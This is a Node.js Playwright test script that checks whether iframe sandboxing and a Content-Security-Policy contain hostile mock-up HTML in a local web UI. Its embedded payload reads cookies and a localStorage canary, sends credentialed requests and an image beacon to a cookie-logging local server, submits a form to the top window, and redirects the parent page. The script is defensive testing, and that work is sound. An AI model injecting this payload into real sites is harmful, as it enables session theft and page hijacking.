// Spike 1 prototype: hostile mock-up HTML shown in the REAL web UI server (test mode), four frame variants.
const { spawn } = require('child_process');
const http = require('http');
const path = require('path');
const root = 'C:/Users/Hamis/code/skills repo';
const { chromium } = require(root + '/node_modules/@playwright/test');
const PORT = 3998, BEACON = 3997;
const results = {};
const beaconHits = [];

const beacon = http.createServer((req, res) => {
  beaconHits.push({ url: req.url, cookie: req.headers.cookie || '' });
  res.writeHead(200, { 'Content-Type': 'image/gif', 'Access-Control-Allow-Origin': '*' });
  res.end('GIF89a');
});

const hostile = (origin, variant) => `
<h1>Mock-up (variant ${variant})</h1>
<script>
(function(){
  var out = {}; var pending = 0;
  function done(k,v){ out[k]=v; }
  function t(k,fn){ try { done(k, String(fn())); } catch(e){ done(k, 'BLOCKED: '+e.name); } }
  t('document.cookie', function(){ return document.cookie === '' ? '(empty)' : document.cookie; });
  t('own origin', function(){ return location.origin; });
  t('localStorage canary', function(){ return localStorage.getItem('canary') || '(none)'; });
  t('parent.document.title', function(){ return window.parent.document.title; });
  t('window.open', function(){ var w = window.open('${origin}/'); return w ? 'opened' : 'null (blocked)'; });
  // external beacon with image, carrying whatever cookies the browser will send
  var img = new Image(); img.src = 'http://localhost:${BEACON}/img?v=${variant}';
  // external + same-origin fetches, credentials included
  var fs = [
    ['fetch beacon', 'http://localhost:${BEACON}/fetch?v=${variant}'],
    ['fetch app page', '${origin}__CHAT__']
  ];
  fs.forEach(function(f){
    pending++;
    fetch(f[1], { credentials: 'include' }).then(function(r){ return r.text().then(function(b){ done(f[0], 'READ status '+r.status+', title: '+((b.match(/<title>([^<]*)/)||[])[1])); }); })
      .catch(function(e){ done(f[0], 'BLOCKED: '+e.name+' '+e.message.slice(0,50)); })
      .then(function(){ pending--; });
  });
  // form post to the app, targeting the top window
  setTimeout(function(){ parent.postMessage({variant:'${variant}', out: out}, '*'); }, 1500);
  setTimeout(function(){ try { var f=document.createElement('form'); f.method='POST'; f.action='${origin}/formtarget'; f.target='_top'; document.body.appendChild(f); f.submit(); } catch(e){} }, 1600);
  setTimeout(function(){ try { window.top.location.href = '${origin}/hijacked'; } catch(e){} }, 1700);
})();
<\/script>`;

(async () => {
  await new Promise(r => beacon.listen(BEACON, r));
  const srv = spawn('node', ['src/web-ui/server.js'], { cwd: root, env: Object.assign({}, process.env, {
    NODE_ENV: 'test', GITHUB_CLIENT_ID: 'x', GITHUB_CLIENT_SECRET: 'x', SESSION_SECRET: 'spike-session-secret-minimum32chars-long',
    PORT: String(PORT), E2E_BASE_URL: 'http://localhost:' + PORT, GITHUB_REPO_OWNER: 'heymishy', GITHUB_REPO_NAME: 'skills-repo', GITHUB_REPO: 'heymishy/skills-repo' }) });
  let log = ''; srv.stdout.on('data', d => log += d); srv.stderr.on('data', d => log += d);
  for (let i = 0; i < 40; i++) { try { await new Promise((ok, no) => http.get('http://localhost:' + PORT + '/', r => { r.resume(); ok(); }).on('error', no)); break; } catch (e) { await new Promise(r => setTimeout(r, 500)); } }

  const b = await chromium.launch();
  const ctx = await b.newContext();
  const page = await ctx.newPage();
  const msgs = [];
  await page.exposeFunction('report', m => msgs.push(m));
  const origin = 'http://localhost:' + PORT;
  const SID = 'e2e' + '0'.repeat(60) + '1';
  await ctx.addCookies([{ name: 'session_id', value: SID, url: origin, httpOnly: true, sameSite: 'Lax' }]);
  await page.request.get(origin + '/test/session');
  const seed = await (await page.request.post(origin + '/test/seed-definition-session')).json();
  global.CHAT = '/skills/definition/sessions/' + seed.sessionId + '/chat';
  const resp = await page.goto(origin + CHAT);
  results.parentTitle = await page.title();
  results.parentStatus = resp.status();
  const posts = []; page.on('request', q => { if (q.method() === 'POST') posts.push(q.url()); });
  const cookies = await ctx.cookies();
  results.signedIn = cookies.map(c => ({ name: c.name, httpOnly: c.httpOnly, sameSite: c.sameSite }));
  results.parentUrl = page.url();
  results.responseHeaders = await page.evaluate(async () => { const r = await fetch('/'); const h = {}; r.headers.forEach((v, k) => h[k] = v); return h; });
  await page.evaluate(() => { localStorage.setItem('canary', 'PARENT-SECRET'); window.addEventListener('message', e => window.report({ origin: e.origin, data: e.data })); });

  const csp = "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; img-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'";
  const variants = [
    ['sandbox allow-scripts, no CSP', 'allow-scripts', false],
    ['sandbox allow-scripts + CSP', 'allow-scripts', true],
    ['sandbox empty (no scripts)', '', true],
    ['control: srcdoc, no sandbox', null, false]
  ];
  for (let i = 0; i < variants.length; i++) {
    const [name, sb, withCsp] = variants[i];
    const html0 = (withCsp ? '<meta http-equiv="Content-Security-Policy" content="' + csp + '">' : '') + hostile(origin, name);
    const html = html0.split('__CHAT__').join(CHAT);
    await page.evaluate(() => { localStorage.setItem('canary','PARENT-SECRET'); if(!window.__l){ window.__l=1; window.addEventListener('message', e => window.report({ origin: e.origin, data: e.data })); } });
    await page.evaluate(([html, sb, i]) => {
      const f = document.createElement('iframe'); f.id = 'v' + i;
      if (sb !== null) f.setAttribute('sandbox', sb);
      f.srcdoc = html; f.style.width = '300px'; f.style.height = '100px'; document.body.appendChild(f);
    }, [html, sb, i]);
    await page.waitForTimeout(3200);
    const before = page.url();
    results['navigatedAway:' + name] = before !== results.parentUrl;
    if (before !== results.parentUrl) await page.goBack().catch(() => {});
    // parent state after: did the parent page get hijacked?
    results['parentStillHere:' + name] = page.url();
  }
  results.postRequestsSeen = posts;
  results.messages = msgs;
  results.beaconHits = beaconHits;
  const fs = require('fs');
  fs.writeFileSync(path.join(__dirname, 'spike1-results.json'), JSON.stringify(results, null, 2));
  console.log(JSON.stringify(results, null, 2).slice(0, 6000));
  await b.close(); srv.kill(); beacon.close();
})().catch(e => { console.log('ERR', e); process.exit(1); });
